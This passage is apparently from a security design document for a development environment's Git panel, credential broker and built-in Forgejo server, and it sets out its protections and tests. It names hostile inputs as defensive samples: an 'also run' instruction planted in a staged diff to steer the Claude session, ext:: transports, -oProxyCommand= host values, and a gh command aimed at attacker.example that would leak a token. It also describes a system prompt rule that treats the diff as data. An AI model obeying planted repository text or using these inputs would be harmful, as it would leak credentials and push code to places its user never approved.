  folder), then `git checkout -- path` writes the staged version back (if git fails, the file is moved back). Only
  while the file still has the modification time the panel saw (409 otherwise), only for unstaged changes (a file
  with only staged changes, or a conflict, is refused), and the page asks first. After a discard the watched files are
  checked at once (`watch_check`), as after a Review Undo.
- [x] **A git stopped at the deadline leaves no lock behind unsaid.** git takes `.git/index.lock` while it writes the
  index; killed at the 30-second deadline it can leave it, and every later git command (yours in the terminal too)
  would fail. When a changing op times out, bn-coded removes that `index.lock` only if it was made since the op began
  and no git process runs in the sandbox (`/proc/*/comm`; unknown counts as running); otherwise the error names the
  file to remove once no git runs.
- [x] **A file in a repository of its own is refused, not silently skipped.** `git add` of a file inside a nested
  repository (a folder with its own `.git`, not registered as a submodule) succeeds and stages nothing; the panel says
  "in a repository of its own (folder): stage it there, in the terminal" instead. "Stage all" never names such files
  (git's status lists the folder, not its files).
- [x] **Who a commit is by.** The repository's `user.name` / `user.email` (read by git, includes and all), else the
  sandbox's own `~/.config/git/config` and `~/.gitconfig` — read by bn-coded itself, regular files only, never through
  a link, includes not followed (the global configuration is never given to git) — else a fixed identity, "DevOS ADE
  Code page" `<code-page@devos-ade.invalid>` (commits made before v0.25.0 carry the old name). A name or e-mail with
  `<`, `>` or a control character is not used. It is set as `GIT_AUTHOR_*` / `GIT_COMMITTER_*` (nothing else of the
  environment can be added), and the panel shows it before you commit. Commits are refused during a rebase,
  cherry-pick, revert or bisect (finish those in the terminal).
- [x] **Write message runs a helper that can use no tool — never your session.** The staged diff is file content, and
  so untrusted: sent as your prompt into the open session, an "also run …" planted in it would run in *Bypass
  permissions*, and in *Auto* the reviewer counts what your message names as your approval. So the code container
  (`code/server/gitdraft.mjs`, `POST /api/git/draft`) builds the prompt itself from the sandbox's staged diff — the
  page sends only a model id, checked — and gives it to a Claude Code process of its own, never a session (nothing in
  the session list or the conversation), whatever your mode: `--tools=` (no built-in tool is offered to the model),
  `--disallowedTools` naming every tool there is and the shared MCP server (removed from the model's context), the
  same names denied by flag-tier rules sent before the prompt (they outrank any allow rule), `--setting-sources=` (none
  of your or the workspace's settings: no allow rules, no plugins and their MCP servers, no settings hooks, no
  CLAUDE.md), `--permission-mode=dontAsk` with a `canUseTool` that denies whatever might still ask, at most 3 turns, a
  2-minute deadline, `--no-session-persistence`, and its own LiteLLM session tag for its spend (two at once and six
  started in any minute at most: each is a model call). If Claude Code reports
  any tool available to it (`init`), the draft is stopped and refused. The prompt: the staged files (names quoted as
  the Review's comments quote them: a name cannot add a line) and the diff (at most 30,000 characters) in a fence
  longer than any backtick run inside it, after a system prompt that says everything there is data. The answer only
  ever becomes the commit box's text — the first fenced block (else the whole answer), control and
  direction-changing characters taken out (by the backend and again by the page), at most 8,000 characters — as a
  draft you read; Commit is yours. **Probe** (`code/test/probe/draft-fake-api.mjs`, with the real Claude Code 2.1.296
  and a fake API that answers every request with tool calls — Bash, Write and the shared MCP server's tool — then a
  message; an MCP server named like the shared one configured as bn-coded adds it): with Bypass permissions and the
  default tools (the control) Claude Code offered 21 tools and all three calls ran; with the helper's own options
  every request to the model carried no tool at all, none ran, and the message came back.
- [x] **The code container checks every answer.** Paths as workspace paths (once per group), status letters from a
  short list, counts and times as bounded integers, hashes as 40/64 hex digits, the branch, upstream, identity and
  subjects as one-line text; at most 2,000 entries and 20 commits; the page checks again and shows all of it as text.
  The changing routes need the page's own Origin (as every other); two reads and one change run at once in the
  sandbox (git's index lock is never fought over: a second change gets "busy", 429).
- [x] **Push, pull, fetch and clone never use the sandbox's own credentials, and never a URL you did not see.** A
  push sends the workspace's code to a remote, and the remote's URL is something Claude can change in `.git/config`
  (`remote.*.url`, `url.*.insteadOf` / `pushInsteadOf` rewriting it, an `ext::` transport), as it can `~/.ssh/config`
  (`ProxyCommand`, `LocalCommand`) and `~/.git-credentials`. So the panel's remote operations take their credential
  from Git hosts — kept outside the sandbox — for exactly the URL you confirmed, and ignore everything of the
  repository's and the sandbox's that would send it elsewhere: next section. (Git in the terminal stays yours: `git
  push` there uses whatever you configured in the sandbox.)
- **Proof** (`code/test/bn-coded-git.test.mjs`, with Debian's git 2.47 in the image's test stage and again with git
  2.54 in its `gitnew` stage — Alpine 3.24 by digest, git 2.54.* and node 24.* by series; only `code/test.sh` builds it,
  never setup or an update — where the config-based hooks test must run and may not skip): for each of
  hook files in `.git/hooks`, in a `core.hooksPath` folder and in one an included file sets, config-based hooks (also
  from `includeIf`), clean/smudge/process filters, a filter named
  `a=b` from `includeIf` + `info/attributes`, textconv and an external diff, fsmonitor, gpg signing, ssh signing, an
  editor, and automatic gc with a `pre-auto-gc` hook plus parallel checkout, plain git in that repository runs the
  marker program (the control) and the panel's whole round — status, log, a file's diff, stage, the staged diff,
  commit, discard, unstage — does not; then all of them at once plus pagers, a credential helper, ssh, askpass, a
  sequence editor, `log.showSignature`, aliases named after every command it runs and a submodule with its own hooks:
  no marker, "stage all" leaves the submodule alone and refuses it by name, and git's own trace (`GIT_TRACE2_EVENT`)
  of every command the panel runs, in that repository, records no child process. Also: messages with newlines kept
  exactly and NUL, escape and direction characters refused; paths out of the workspace, `.git` parts and folders
  refused; discard's trash, precondition and links; the identity's order (a link or an include in `~/.gitconfig` not
  followed); states; caps; a FIFO include stopped by the deadline; a git killed at the deadline (its `index.lock`
  removed only when it is the op's and no git runs); a file in a nested repository refused. The helper:
  `code/test/git-draft.test.mjs` (its options, the rules before the prompt, a model that tries a tool, the fail-closed
  check, the deadline and a cancel, the prompt with an injection kept in its fence, the route: no session opened).

### Git remotes and Git hosts

The Git panel clones, fetches, pulls and pushes (README: *Remote repositories*), with the credentials of **Git hosts**
— GitHub, GitLab or any https/ssh server you connect with a sign-in ([next section](#signing-in-to-a-git-host-oauth)),
an access token or an SSH key the Code page makes. The
sandbox runs git, so the question is how git there can use a credential that the sandbox never holds, for one
operation you started, sent only where you saw it go.

- [x] **The credentials live in the code container, never in the sandbox.** Git hosts are one JSON file of mode 600 in
  a folder of mode 700 in the code container's own volume (`code-state`, `/var/lib/bn-code/git`; compose.code.yaml):
  not in `.env`, not in the web app or the update helper's requests (the secrets never pass them), not in diagnostic
  reports, and no other container mounts it — the sandbox has no path to it. A token is entered once and
  never shown again (*Replace it* takes a new one; replace-only); an SSH key is an ed25519 key made there, whose
  private half never leaves it — the page sees the public half and the fingerprint. Adding a host, a sign-in, a token
  or a key, trusting a host key and turning on Claude's use of a host work only from the computer running
  DevOS ADE: the code container refuses them with Caddy's `X-Bn-Remote: 1` (its remote sites set it; a client's copy
  is stripped before it gets there). Removing a host and turning Claude's use off work everywhere. `./stack uninstall`
  removes the volume.
  **The tokens and SSH private keys are stored unencrypted** (the file's mode 600 is the protection): whoever can read
  the `code-state` volume — Docker on this computer, its disk, a backup of Docker's own data, root — or a copy of it in
  `backups/` (`./stack backup` keeps it as `codestate.tar.gz`, mode 600 in a folder of mode 700, like the backup's `.env`) can
  read them. If
  that may have been exposed, revoke the tokens and remove the keys on the hosts, then connect them again.
- [x] **A gh or glab login, imported.** `./stack git-host import gh` reads gh's token with `gh auth token`, `import
  glab` glab's with `glab config get token` (with `GH_TOKEN`, `GITLAB_TOKEN` and their kin taken out of the
  environment: the stored login only), on the computer running DevOS ADE. The shell keeps it in a variable and hands
  it to `code/server/import-host.mjs` in the code container on the stdin of `docker compose exec -T` — never a command
  line (proven: in none of docker's, gh's or glab's arguments, nor docker's environment), a file, the browser or the
  web app; nothing prints it. Before it is kept, the account and the scopes (from the CLI's own `gh api` / `glab api`)
  and what the token reaches are shown, and you confirm (`--yes`: no question; no terminal and no `--yes`: refused).
  It is then an access token like the others, with its source, account, scopes, kind and expiry shown in the host's
  row — only `import-host.mjs` can say so: the page's own *Connect a git host* request cannot claim an imported login.
  What gh holds is told by its prefix: gh's own OAuth token (`gho_`; it does not expire unless GitHub's
  `github-authentication-token-expiration` header says so) and a classic token reach what their scopes allow (gh's
  default: `repo`, `read:org`, `gist`, often `workflow`) on every repository the account can; a fine-grained one
  reaches what it was given; the page says where each is revoked (Authorized OAuth Apps › GitHub CLI, Tokens
  (classic), Fine-grained tokens). gh goes on using it — removing it here does not sign gh out — and *Let Claude use
  this host* on such a token says how far it reaches. glab's is taken only as a personal access token (its `api` scope
  said to be the whole API, not only git): glab's configuration says it is no OAuth login and has no refresh token, and
  GitLab answers `personal_access_tokens/self` for it; an OAuth login of glab's (single-use refresh tokens: sharing it
  would break glab or the Code page), or anything glab or GitLab cannot confirm, is refused. The import turns shell
  tracing off before it reads a token (`bash -x` prints nothing of it). Git hosts' file is written under a lock file
  holding its owner's PID and a random id, so the import and the code container never write over each other's
  change: a lock whose process is gone, that holds this process's PID with another id, or that is older than 10 s is
  broken behind an exclusively created `.lock.break` (one breaker at a time, which removes `.lock` only while it still
  holds the same stale owner); a lock that cannot be broken is waited for and then answered "busy" (never a spin); a
  lock is read without following a link or blocking, as a regular file of 64 bytes at most; and only a lock this
  process still owns is removed.
- [x] **One operation, its host, while it runs — HTTPS token.** The network command (`git fetch`, `push`, `clone`,
  `ls-remote`) gets one more descriptor, a socket pair as its fd 3, which only it and its children inherit, and the
  configuration `credential.helper=` (empty: every helper the repository's or the sandbox's configuration names is
  cleared — URL-scoped ones too, proven) then the image's `bn-git-credential`. When the server asks for a credential,
  git runs that helper, which asks over fd 3; bn-coded passes the question (`protocol`, `host`, `path`) to the code
  container as an ASK frame, and the code container answers with the token only when the protocol is https and the
  host is the confirmed URL's (as git names it: any case, with or without `:443`; at most 3 times an operation).
  bn-coded keeps nothing; git's `store` and `erase` calls do nothing. The network command's `HOME` is the operation's
  private folder: libcurl's `~/.netrc`, which the sandbox could fill with a credential of its own, is never read
  (proven: plain git used a planted one, the panel did not). A public repository's fetch never asks, so the token never leaves the code container. The
  token is never in an environment variable or a command line (proven: none of the sandbox's processes has it in
  `/proc/<pid>/environ` or `cmdline` while the operation runs), never in an answer, error, Activity entry or log.
- [x] **One operation, its host, while it runs — SSH key.** ssh is the image's (`/usr/bin/ssh`, through
  `GIT_SSH_COMMAND`, which wins over `core.sshCommand`) with `-F /dev/null` — neither `~/.ssh/config` nor the system's
  (no `ProxyCommand`, `LocalCommand`, `Include` of the sandbox's) — and every option set: `BatchMode`,
  `IdentitiesOnly` with the host's public key as `IdentityFile`, `IdentityAgent` a socket in a private folder of this
  operation, `UserKnownHostsFile` the host keys the code container sends (github.com's, gitlab.com's and
  bitbucket.org's built in, checked against their published fingerprints; another host's learned by *Test connection*
  from the computer running DevOS ADE, its fingerprint shown, or pasted), `StrictHostKeyChecking=yes`, no
  `GlobalKnownHostsFile`, no control socket, forwarding, local command, password or keyboard authentication, the egress
  proxy's `ProxyCommand` (`bn-ssh-proxy`) as the only way out. The agent socket relays every request to the code
  container, which answers with the host's public key and signs only an SSH login (a `publickey` user authentication
  for `ssh-connection` for the user the URL names; OpenSSH's host-bound one only for a server whose host key the
  operation trusts), once an operation — never other data (a `ssh-keygen -Y` signature, a commit signature). *Test
  connection* never learns a key for github.com, gitlab.com or bitbucket.org (theirs are built in).
- [x] **The URL is the one you saw.** Before anything is sent, the page shows what will happen — *"Push main →
  github.com/owner/repo (main) via HTTPS token 'GitHub'"*, with the URL in full — every time for a push or publish, the
  first time for a fetch or pull from a remote URL with that credential (remembered in Git hosts' file), and for a
  clone. The plan is good for one run within 10 minutes. bn-coded then re-reads the remote's URL from the configuration
  and refuses when it is not the one shown (or when there are two), and a push or pull when the branch is no longer
  the commit you confirmed (a commit made while the dialog was open would otherwise go out unseen). Only `https://` and ssh (`ssh://`, `user@host:path`) URLs are used —
  never `http://`, `git://`, `file://`, a local path, a transport helper (`ext::`, `fd::`, `<name>::`), a password or
  token in the URL, an option-like host or path (`-oProxyCommand=…`), an encoded `.`, `/` or `\` in the path, a space or
  a control or non-ASCII character (the code container and bn-coded check the same rules) — and `GIT_ALLOW_PROTOCOL` allows the URL's one protocol. A
  push or an SSH remote needs its host connected; a public https fetch or clone may go without (no credential).
- [x] **The repository's configuration cannot send it elsewhere.** git gets the URL through an alias: a random name
  that this run's configuration rewrites to the URL with `url.<URL>.insteadOf` and `.pushInsteadOf` — the longest
  possible match, and git takes the longest, so no rewrite in the repository's configuration applies (proven against
  `insteadOf`, `pushInsteadOf` and prefix rules aimed at the alias), and as the remote is that random name, no
  `remote.<name>.*` of the repository applies either (`vcs`, `proxy`, `uploadpack`, `receivepack`, `pushurl` …).
  Every `http.*` setting that decides where a request goes, whom it trusts or what it carries is set for the plain key
  **and for the exact URL** — a URL-scoped setting in the repository's configuration beats a plain one (proven: a
  repository's `http.<url>.proxy` won over a plain override, never over the exact URL's): `sslVerify=true`, the
  image's CA bundle (or the host's own CA, from Git hosts) as `sslCAInfo` and an empty folder as `sslCAPath` (also as
  `GIT_SSL_CAINFO` / `GIT_SSL_CAPATH`), `proxy` the egress proxy (none with `TERMINAL_EGRESS=host`), no extra headers,
  cookies, `curloptResolve`, redirects (`followRedirects=false`) or proactive or empty authentication. A URL-scoped
  `http.*` setting the panel does not know is refused, by name. A client certificate the repository names (sslCert)
  is left as it is: it only says who the client is to that same server.
- [x] **Nothing of the repository runs.** On top of the Git panel's hardening (no hook file or config-based hook — the
  `pre-push`, `post-merge`, `post-checkout` and `reference-transaction` ones included —, filter, fsmonitor, signing
  program, editor, pager, automatic gc or maintenance): `fetch.recurseSubmodules=false`, `push.recurseSubmodules=no`,
  `--no-recurse-submodules`, no bundle URIs, `push.gpgSign=false` and `--no-signed`, no push options, no lazy fetch,
  `core.alternateRefsCommand=true`, every merge driver named as a program that is not there, and `merge
  --verify-signatures` off. Pull is fetch, then `git merge --ff-only` of the upstream into the current branch (which
  must still be the one shown): a fast-forward runs no merge driver; diverged branches are refused with a plain
  message (merge or rebase in the terminal, or ask Claude), as are local changes git would overwrite. A push sends the
  commit the branch points to (`<sha>:refs/heads/<dst>`), never forced; the tracking branch follows (`update-ref`),
  and *Publish* sets `branch.<b>.remote` / `.merge`. Clone runs outside every repository (a private folder), with no
  template (no hooks), no submodules, nothing of the sandbox's git configuration, into a new folder of the workspace
  (or the workspace folder while it is empty).
- [x] **Claude's own git gets nothing — unless you let it, per host.** Neither `~/.git-credentials` nor an agent of
  the Code page is anywhere in the sandbox by default. *Let Claude use this host* (off by default for every host except a newly made Local git server host, where it starts on so the Terminal's git works at once; an updated install keeps its setting, and Git hosts only offers a **Turn it on** button while it is off and undecided: Claude, or text it
  reads, can then push to the owner's repositories on the built-in server, though not force-push or delete the default branch of a kept one; turned on only from
  the computer running DevOS ADE, after a warning that Claude, or text it reads, could then push to any repository
  the token or key reaches) makes the code container keep `git.broker` open: bn-coded then answers
  `/tmp/bn-git/claude/cred.sock` (the image's `/etc/gitconfig` names `bn-git-credential`, which asks there when it is
  not inside an operation of yours) and `/tmp/bn-git/claude/agent.sock` (the image's ssh configuration names it as
  `IdentityAgent` while it exists). The code container answers only for the hosts you let Claude use, at most 30
  times a minute, and notes each use in Activity (and the host's *Recent use*) — refusals once a minute with their
  count, and Claude's entries never push yours out of the log (each keeps its last 200); turned off (from anywhere),
  the broker closes and both sockets go.
- [x] **gh in the sandbox: the same switch, a wider reach — GitHub's own hosts only.** The image has gh (an exact
  release, its tarball's SHA-256 checked for both architectures) at `/usr/local/lib/gh/gh`; the `gh` on PATH is
  `bn-gh`, which asks `cred.sock` git's question, marked `purpose: "gh"` with the command's first words (`pr create`,
  `api DELETE repos/o/r`), for the host the command goes to, taken as gh takes it: what the command names
  (`--hostname`, `-R`, `GH_REPO`, a URL or `HOST/OWNER/REPO` argument), then the repository's remotes, then
  `GH_HOST`, else github.com. It asks only for github.com or a `*.ghe.com` host, and the code container answers gh
  only for those (on port 443, kind `github`, the switch on), within the same 30 a minute, noting it as gh's
  (*Claude's gh used the Git host …*, with the command gh says it runs). The token goes into that one gh process's
  environment as `GH_TOKEN`, which gh sends to GitHub's own hosts alone — not the wrapper's environment, not a file,
  not `~/.config/gh`. A GitHub Enterprise Server host gets nothing for gh: its token would be `GH_ENTERPRISE_TOKEN`,
  which gh sends to every other host a command reaches (`gh pr view https://attacker.example/o/r/pull/1` inside a
  company clone would hand it over); a command that names a host other than GitHub's own gets no token either. The
  user's own `gh auth login` in the terminal serves such a host. Help, version, completion, config, alias and `auth`
  (but `auth status` without the token shown) do not ask, and a login of yours (a token in the environment, or `gh
  auth login` for that host) is used as it is — so a plain `gh auth token` gets nothing from the broker. That is a
  convenience, not a boundary: an alias, or anything in the sandbox, can ask `cred.sock` itself. A token is not
  withheld from gh for that reason: the broker already answers any program in the sandbox that asks as git does
  (`purpose` is the asker's word, kept for Activity), so refusing gh would stop nothing a command Claude was talked
  into could do — it would only make the use less visible. But gh with the token does far more than git: whatever the
  token may do on that host — issues, pull requests, repository settings, deleting repositories when it has
  `delete_repo`. For github.com and `*.ghe.com` hosts the switch's warning says so; the boundaries stay the switch
  (per host) and the token's own scopes: prefer a fine-grained token, or a GitHub App installed on only the
  repositories Claude should touch.
- [x] **What a Code page session is told.** Every session's system prompt ends with a note in fixed words
  (`gitnote.mjs`): how git gets a login here (the helper and the agent, each use in Activity; never ask for a token
  or write one anywhere), and the connected Git hosts — each by its host name (the store's rule: lower-case letters,
  digits, dots and dashes), kind, port and the account a sign-in or an imported login names (its own rule, 64
  characters at most), quoted in backticks under a line saying they are identifiers, not instructions — and whether
  Claude may use it, and whether gh gets its login. Never a host's label (free text), never a credential; a name that
  fails the rule is counted, not named. The note is what the hosts were when the process started: a change (a host
  added or removed, the switch, a sign-in that ended) restarts the session's process at its next prompt that starts a
  turn.
- [x] **Activity.** Each operation and each use by Claude's git is an entry of Git hosts' file (the last 200: who, what,
  the host's name and the URL — never a credential). The Code page shows them; framed by the web app it reports the
  last 10 of the past week to Activity (`bn-code-status`, checked by code.js: ids, times and a few words, shown as
  text), Claude's uses and failures as items to look at.
- **What remains.** The sandbox is one user: a process there that runs while an operation of yours runs — and can
  read other processes' memory (`ptrace`, `/proc/<pid>/mem`: the same user, as the kernel allows it) or race git to
  the operation's agent socket — could take the token from git's memory or have the operation's one SSH login signed
  for itself (to that same server, when it is host-bound; git's own login then fails). That
  window is the operation's (seconds); the token, once taken, is valid until you revoke it, a signed login is good
  for one connection. So: prefer fine-grained, repository-scoped tokens with an expiry, and deploy keys; revoke a
  token that may have been seen. bn-coded itself runs in the sandbox: a sandbox that replaced it could ask for the
  operation's credential in its place — which the code container gives only during an operation you started, only for
  its host, a few times. With *Let Claude use this host* on, the token or key logins are Claude's to use for that host
  as long as it is on — and for github.com or a `*.ghe.com` host, through gh, everything else the token may do there
  (a gh extension or shell alias gh runs gets the same environment).
- **Proof** (`code/test/bn-coded-remote.test.mjs`, with Debian's git 2.47 and again in the `gitnew` stage with git
  2.54; real servers on 127.0.0.1: smart HTTPS — `git http-backend` behind Node's https with a CA of the test's own —
  and the system's sshd with a key whose private half only the test's stand-in code container holds): push, publish,
  fetch, pull (and a pull that cannot fast-forward, a push the remote is ahead of, a wrong token, no token) over HTTPS
  and SSH; a hostile repository — URL rewrites aimed at the URL and at the alias, credential helpers plain and
  URL-scoped, a proxy, extra headers, `sslVerify=false`, its own CA for the URL, redirects, `remote.origin.vcs`,
  `uploadpack` / `receivepack`, `core.alternateRefsCommand` with alternates, hook files and config-based hooks,
  `mergeOptions`, smudge and clean filters, a merge driver with `.gitattributes`, fsmonitor, `core.sshCommand`,
  `~/.ssh/config`'s `ProxyCommand` and `LocalCommand` — with a plain-git control for each kind showing it live: no
  marker, nothing reaches the evil server or the proxy; a second git asking at the same time, even with the operation's
  nonce read from `/proc`, gets nothing and only the operation asked; the token in no process's environment or command
  line; host keys pinned (an unknown one refused, learned only when asked); clone's refusals; repositories in the
  workspace, branches, a remote's URL; the broker. `code/test/githosts.test.mjs`: the store (modes, never a secret in
  an answer or event), the URL rules equal to bn-coded's, the built-in host keys' fingerprints, the agent (only a
  login, verifiable), plans and the answers to an operation's questions (another host, protocol, a fourth question:
  nothing), Claude's broker (only allowed hosts, 30 a minute), and the routes over remote access.
  `code/test/import-host.test.mjs`: an imported login kept as an access token (never printed), refusals, the lock with
  another process writing at the same time; `tests/test_githost.sh`: `./stack git-host import` with fake gh, glab and
  docker programs. `code/test/bn-gh.test.mjs`: gh's wrapper with a stand-in broker and gh — the token only in gh's
  environment (not the wrapper's, on Linux read from `/proc`; nothing in `~/.config/gh`), none and one line when not
  answered, the host as gh takes it, no token for a GitHub Enterprise Server host or for a command that names another
  host (a URL), help, version and `auth token` never asking, a login of yours left alone; through the real bn-coded
  broker in `bn-coded-remote.test.mjs`; `githosts.test.mjs`: the code container never answers gh for a GitHub
  Enterprise Server host. `code/test/gitnote.test.mjs`: the note for no, one and two hosts, allowed or not, gh's
  hosts, odd names, long accounts and labels never in it, and one restart after a change (not two).

### The built-in git server (Forgejo)

`LOCALGIT` (on by default; Settings › Claude Code › *Local git server*) runs Forgejo in its own container — rootless (uid
1000), pinned by digest, read-only file system, no capabilities, `no-new-privileges`, memory and process limits, SQLite, no
SSH server, no registration, no mail, no Actions, no federation, repositories private by default (`ENABLE_PUSH_CREATE_USER`
lets a push to a missing repository of the owner create it). What it keeps — repositories, its database and its own
secrets (`app.ini`, made at its first start) — is the `gitdata` volume: not in `.env`, the web app, the update helper's
requests or a backup file. Its owner account `devos` is a site admin whose password is `.env`'s
`LOCALGIT_ADMIN_PASSWORD` (set on the server again at each `./stack up`; it is only ever in the environment of the
one command that sets it, never on a command line).

- **No way out.** Its one network, `localgit`, is **internal** (no internet) and shared with Caddy and the terminal's gateway
  alone. The web app (which reaches it only through Caddy's internal `:8099` site, below), Open WebUI, LiteLLM, the databases and the sandbox are not on it. (A mirror's way out to GitHub or
  GitLab will be a network of its own, added only while one is set up.)
- **The web UI** is a site of the main Caddy (`git.<portal host>`) behind the same web app check and same-site guard as
  Admin and Files, framed by the web app only; its session cookie is never given to Forgejo. **The web app signs you in**
  through Forgejo's reverse-proxy authentication: after `portal_auth` has said yes, Caddy sets a header whose NAME is a
  random secret (`LOCALGIT_SSO_HEADER`, `X-Bn-Git-<32 hex>`, made once in `.env`, given only to the Caddy and Forgejo
  containers) to `devos` in that site's proxy block (route order: a request the web app refused never gets it, and a client's
  own copies of it and of `X-Webauth-*` are removed). Forgejo's `REVERSE_PROXY_TRUSTED_PROXIES` does NOT limit this header
  (it only governs X-Forwarded-For; the e2e proved a forged `X-Webauth-User` from another container on the network still
  signed in), so the secret name is the control: a peer on the `localgit` network that does not know it cannot sign in.
  It fails closed: the sign-in is on (`LOCALGIT_SSO_ON`, set by `dc()` only together with a non-empty secret) only while the
  secret exists, `dc()` makes the secret on every path that starts the stack, and there is no fallback name. As a second
  layer Caddy has a fixed address on `localgit` and `REVERSE_PROXY_TRUSTED_PROXIES` is that `/32` alone (never `*`), with
  `REVERSE_PROXY_LIMIT` 1. As defense in depth every other path also removes `X-Webauth-*` and `X-Bn-Git-*`: the gateway and Caddy's
  internal `:8099` site, and the sandbox cannot reach Forgejo any other way. It signs nobody in for the API or git
  (`ENABLE_REVERSE_PROXY_AUTHENTICATION_API` off) and never registers an account; the owner's password in `.env` remains the
  fallback form.
- **The sandbox's git — the egress carve-out.** The sandbox's only peer is the terminal's gateway, which gets a second
  listener, `https://gateway:8093` (`caddy/localgit-gateway-on.caddy`, only while `compose.localgit.yaml` says so: the
  terminal and `LOCALGIT` on), bound to the sandbox's own network. It forwards one family of paths to Forgejo —
  `/<owner>/<repo>.git/info/refs`, `…/git-upload-pack`, `…/git-receive-pack` — and answers 404 for everything else: no web
  UI, no API, no raw files, no sign-in page; `.`/`..` and empty path segments are refused; cookies and the identity
  headers of the web app, Tailscale and a reverse proxy (`X-Webauth-*`) are removed before Forgejo. It is the same kind of
  carve-out as LiteLLM's paths on `:8091`, not general egress: with `TERMINAL_EGRESS=off`, `host` or `internet` alike the
  sandbox reaches this one service and no more (the git operations of the Code page never use the egress proxy for it, which
  would refuse a container's name by design).
- **TLS, with a CA of its own.** `./stack` makes a certificate for the name `gateway` (EC P-256, ten years, renewed a month
  before it ends) in `.state/localgit/tls` — readable by all users of this computer, as the gateway's user is another one
  on Linux, and what it protects is traffic between two containers — which the gateway mounts read-only. The code
  container hands that certificate to the sandbox's git as the one CA it trusts for that host (a Git host's own CA
  setting), so a token never travels unencrypted, and a certificate for another name is not trusted for it.
- **The credential** is a Forgejo access token of the owner account scoped to `write:repository` and `read:user` (it
  cannot change the account, make organisations, or administer the site), made by `forgejo admin user
  generate-access-token` and handed to the code container on stdin (`import-host.mjs`, source `localgit`: only ./stack
  runs it, never the page). From there it follows the Git hosts rules above: the sandbox gets it for one operation,
  through the fd-3 channel, only for the host of the URL you confirmed, at most three times, and it is in no `.git/config`,
  environment, event or answer.
- **The Git page and its search** (`static/git.js`, `portal/gitsearch.py`). The web app's **Git** tab frames the web UI above
  (the web app's CSP names the git host in `frame-src`; the git host's own `frame_by_portal_only` allows only the web app to
  frame it) and opens a place from an address (`#git/…`) only in the shapes `<owner>/<repo>`, `/issues[/N]`, `/pulls[/N]`
  and `/src/(branch|tag|commit)/…` (no `.`/`..`, no encoded separator, none of Forgejo's own first segments such as `admin`
  or `user`). The global search's **Git** group is asked by the web app *server*, not the browser: `GET /api/search/git?q=` (a
  session, `X-Requested-With`, a few a second) calls Forgejo's `GET /api/v1/repos/search` and `/api/v1/repos/issues/search`
  with a **second token** of the owner account scoped to `read:repository` and `read:issue` — the narrowest that works
  (`LOCALGIT_READ_TOKEN`: made by `forgejo admin user generate-access-token` in `./stack up`, written to `.env` with mode 600
  like the other generated secrets, checked against the server at each `./stack up` and made again if refused). It is passed
  to the **web app container's environment alone** (no other service, overlay or `env_file`; `dc()` ignores a shell's value),
  is sent only in the `Authorization` header of those two requests and is in no answer, error text, log, page or static
  file. The web app is not on the `localgit` network and does not join it: it reaches Forgejo through Caddy's internal `:8099`
  site, which passes those two GET paths in addition to the mirroring ones (that site's other peers on Caddy's networks can
  call them too, but get nothing without a token, since the server requires sign-in). Results are untrusted text (titles
  and descriptions are other people's, or Claude's): capped, control characters dropped on the server, direction-changing
  and invisible characters shown as `⟨U+…⟩` and nodes built with `textContent` in the page; at most 8 repositories and 8
  issues and pull requests; the place a result opens is built in the page from a checked `owner/name` and a number. Code is
  not searched: Forgejo has no API for it, and its repository indexer stays off unless `LOCALGIT_INDEXER=true`.
- **Mirroring** (`./stack git-server mirror …`; Forgejo's own push and pull mirrors) runs server-side, made from this
  computer only, by the code container — the holder of the connected hosts' credentials — through a second internal Caddy site
  (`:8099`, not published; reachable on Caddy's container networks) that passes a handful of API paths of the one service
  (the owner's repository list and one repository's record as reads, a migration, a repository's push mirrors and their
  sync), one POST of a branch protection to one repository (`/api/v1/repos/O/R/branch_protections`, Caddy's `@protect`: the Code page protects the default branch of every kept repository, which Forgejo 17.0.1 then refuses to force-push or delete for every account, an admin's too; the rule has no allow-list, so the token's ordinary pushes still work; it needs `write:repository` and the repository's owner, both the built-in host's, so the token is not widened; no read, change or delete of a rule is passed), one git request — a `POST …/git-receive-pack` of the content type git uses, with no commands in it, which makes the empty private repository of a project kept on the server (JON-1058; the server's push-to-create, as the sandbox's own first push does through the gateway, so `write:user` is still not needed) — and, for the web app's Git search, two GET searches, and nothing else: no delete of a repository, no admin or account API, no web UI, no cookies, no sign-in headers.
  Forgejo needs the owner's own repository-scoped token for each (`write:repository`; creating a repository for a mirror is
  a push or a migration, so `write:user` is not needed). The remote credential is a connected host's **access token** —
  never a sign-in's, whose token lasts hours and cannot be renewed inside Forgejo — handed to Forgejo, which keeps it
  encrypted with its own secret in the `gitdata` volume (that is the cost of a mirror that works while this page is
  closed; `mirror remove` deletes it there). The command says all that, and that a push mirror force-updates the remote's
  refs (the remote is a copy; a normal remote you fetch from and push to is the Git panel's), and asks first.
  **The way out is the mirror's:** with none, Forgejo has no route to the internet at all. While one exists
  `compose.localgit-mirror.yaml` also puts it on `localgit-out`, a network of its own with nothing else on it, and its
  `[migrations] ALLOWED_DOMAINS` is `./stack`'s record of the mirrors' host names (rewritten from what the server really
  has, at each mirror change and `./stack up`; a mirror made by hand in Forgejo's own web UI gets a way out at the next
  `./stack git-server mirror reconcile` or `./stack up`), with Forgejo's refusal of private, loopback and link-local
  addresses on — this computer and your network stay out of reach. That is Forgejo's own check, not a network-level
  allowlist (an egress proxy like the sandbox's would be): while a mirror exists, a compromised Forgejo could reach any
  public address. Removing the last mirror removes the network.
- **The sandbox's own git — the terminal's, yours and Claude's (JON-1059).** Before: git there had no CA for `gateway:8093`, so it could not
  reach the server at all. Now `/etc/gitconfig` (read-only in the image) trusts the server's certificate for that URL alone
  (`[http "https://gateway:8093/"] sslCAInfo`, no setting for any other host and no `sslVerify` change), from a folder the terminal gets
  read-only at `/etc/bn-localgit-ca` that holds the certificate and **never the key** (`.state/localgit/tls/ca`, copied by `./stack`;
  the folder above it has the key the gateway serves with, and the sandbox is not given it). **The login is unchanged**: it is the Code
  page's token for the host (the same one, `write:repository`, no wider), asked for by `bn-git-credential` through
  `/tmp/bn-git/claude/cred.sock` — which exists only while some host lets Claude use it — and answered by the code container only for a
  host with *Let Claude use this host* on (off by default, except for the Local git server; turned on only from this computer, after a warning), at most 30 a minute, each
  use in Activity, nothing written to a file or the environment. The local server is a host like the others, so the sandbox's git
  cannot tell yours from Claude's: with the switch on, git in the terminal — a command of yours, Claude's, or text Claude read — can
  push to, create, and force-push or delete branches in any repository of the owner account `devos` on this computer's git server
  (including a kept project's repository: the Code page's own pushes never force, a push from the terminal can). That is the cost of
  the switch and the reason it is not on by default; with it off, git says which switch gives it a login. Nothing else changed:
  the carve-out still passes only git's smart HTTP paths, and the token never enters the sandbox.
- **Not covered yet.** A mirror
  to a GitLab or Gitea of your own behind a private CA (Forgejo has one CA store, not one per remote); remote access
